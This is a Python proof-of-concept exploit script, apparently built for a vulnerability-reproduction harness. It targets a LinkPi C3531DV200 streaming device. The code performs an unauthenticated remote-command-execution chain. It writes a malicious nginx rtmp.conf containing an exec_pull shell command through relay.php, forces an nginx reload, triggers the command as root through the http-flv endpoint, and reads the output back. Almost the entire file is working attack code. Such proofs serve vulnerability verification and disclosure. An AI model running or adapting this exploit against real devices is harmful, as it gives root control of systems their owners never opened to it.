#!/usr/bin/env python3
"""VULN-relay-rtmpconf-execpull-rce - LinkPi C3531DV200 20260930: unauthenticated write of
the nginx rtmp config via relay.php -> setLphAuth reload -> nginx-rtmp exec_pull
runs an attacker command as root.

Chain (through the nginx front-end on port 80, no authentication):

  1. POST /link/relay.php  {"url":"conf/updateRtmpConf",
                            "data":"<full nginx rtmp.conf text>"}
       -> Conf::updateRtmpConf() (conf.php:139-147)
          file_put_contents('/usr/nginx/conf/rtmp.conf', $param)
       (relay.php is the unauthenticated dispatcher of CVE-2026-155911.)
     The attacker writes a complete rtmp.conf whose `application live` keeps
     `on_play http://127.0.0.1/link/rtmpAuth.php` (required by the http-flv
     module's flv_live handler) and adds

         exec_pull /bin/sh -c "id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>";

  2. POST /link/relay.php  {"url":"root/setLphAuth","data":"0"}
       -> Root::setLphAuth() (root.php:213-226) writes /link/webflex/.htaccess and
          exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')
     nginx reloads and the new rtmp.conf becomes live.

  3. GET /flv?port=1935&app=live&stream=<unique>   (nginx-http-flv-module 1.2.4)
       the http-flv handler connects to 127.0.0.1:1935 and plays app `live`;
       nginx-rtmp's exec_pull runs the command.  The response hangs waiting for
       the stream (the PoC sends it with a short timeout and ignores the timeout).
       The command runs as root (nginx `user root root`).

  4. Readback: GET /config/<probe>  (nginx /config/ -> /link/config/, unauth)
     -> "uid=0(root) gid=0(root) groups=0(root)".

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import json
import os
import re
import secrets
import socket
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def relay(base, url, data):
    payload = json.dumps({"url": url, "data": data})
    return http_request(base + "/link/relay.php", method="POST",
                        headers={"Content-Type": "application/json"},
                        data=payload.encode("utf-8"))


def decode_addr(a):
    ip_hex, port_hex = a.split(":")
    raw = bytes.fromhex(ip_hex)
    return ".".join(str(b) for b in raw[::-1]), int(port_hex, 16)


def established_http_peers(proc_tcp_text, local_port=80):
    peers = []
    for line in proc_tcp_text.splitlines():
        f = line.split()
        if len(f) < 4 or not re.fullmatch(r"\d+:", f[0]):
            continue
        try:
            lip, lport = decode_addr(f[1])
            rip, rport = decode_addr(f[2])
        except Exception:
            continue
        if f[3] == "01" and lport == local_port:
            peers.append((lip, lport, rip, rport))
    return peers


class HoldConn:
    """Keep one HTTP keep-alive connection to nginx open while the injected
    `cat /proc/net/tcp` runs, so the snapshot contains an ESTABLISHED :80
    connection from the non-loopback Docker port-forward client."""

    def __init__(self, host, port):
        self.sock = None
        try:
            s = socket.create_connection((host, port), timeout=5)
            s.sendall(("GET /dashboard.php HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n"
                       % host).encode())
            s.settimeout(3)
            try:
                s.recv(512)
            except Exception:
                pass
            self.sock = s
        except Exception:
            self.sock = None

    def close(self):
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    probe = "rtmp_%s.txt" % secrets.token_hex(4)
    srcprobe = "rtmp_src_%s.txt" % secrets.token_hex(4)
    stream = "s%s" % secrets.token_hex(4)
    checks = Checks()
    evidence_parts = []

    # 1. control: UI is session gated
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # 2. control: probe absent
    st, _, _ = http_request(base + "/config/" + probe)
    checks.add("control: GET /config/%s -> 404 before trigger" % probe, st == 404, "HTTP %s" % st)

    # 3. write /usr/nginx/conf/rtmp.conf via unauth relay conf/updateRtmpConf
    rtmp = (
        "rtmp {\n"
        "  server {\n"
        "    listen 1935;\n"
        "    application live {\n"
        "      live on;\n"
        "      on_play http://127.0.0.1/link/rtmpAuth.php;\n"
        "      exec_pull /bin/sh -c \"id > /link/config/%s; cat /proc/net/tcp > /link/config/%s\";\n"
        "    }\n"
        "  }\n"
        "}\n" % (probe, srcprobe)
    )
    st, _, body = relay(base, "conf/updateRtmpConf", rtmp)
    checks.add("trigger1: POST /link/relay.php conf/updateRtmpConf writes /usr/nginx/conf/rtmp.conf",
               st == 200 and "success" in body, "HTTP %s body[:80]=%r" % (st, body[:80]))

    # 4. reload nginx via unauth relay root/setLphAuth
    st, _, body = relay(base, "root/setLphAuth", "0")
    checks.add("trigger2: POST /link/relay.php root/setLphAuth -> nginx -s reload",
               st == 200 and "success" in body, "HTTP %s body[:80]=%r" % (st, body[:80]))

    # nginx -s reload returns before the new worker takes over
    time.sleep(1.5)

    # keep-alive connection for the source-address evidence
    hold = HoldConn(host, port)

    # 5. trigger the rtmp play via the http-flv endpoint; exec_pull runs on play
    st, _, _ = http_request(base + "/flv?port=1935&app=live&stream=" + stream, timeout=3)
    print("[info] GET /flv?port=1935&app=live&stream=%s -> %r (timeout expected; stream never comes)"
          % (stream, st))

    # 6. verify: probe appears
    ok, body = False, ""
    st = 0
    deadline = time.time() + 20
    while time.time() < deadline:
        st, _, body = http_request(base + "/config/" + probe)
        if st == 200 and "uid=0(root)" in body:
            ok = True
            break
        time.sleep(0.3)
    checks.add(("verify: GET /config/%s -> uid=0(root) (nginx-rtmp exec_pull)" % probe),
               ok, "HTTP %s body=%r" % (st, (body.strip()[:120] if body else "")))
    if ok:
        evidence_parts.append("GET /config/%s -> %r" % (probe, body.strip()[:60]))

    # 7. source-address evidence from the same injected command
    st, _, body = http_request(base + "/config/" + srcprobe)
    peers = established_http_peers(body) if st == 200 else []
    nonloop = [p for p in peers if p[2] not in ("127.0.0.1", "0.0.0.0")]
    checks.add("source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer",
               bool(nonloop), "peers=%r" % (peers[:3],))
    if nonloop:
        evidence_parts.append("container-side source %s" % nonloop[0][2])

    hold.close()

    # 8. control: web tier unaffected
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php after trigger -> still 302 (web tier unaffected)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # let dumpcap flush the last exchange to disk before repro-verify stops/archives it
    time.sleep(1.5)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "root command execution via nginx rtmp exec_pull")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
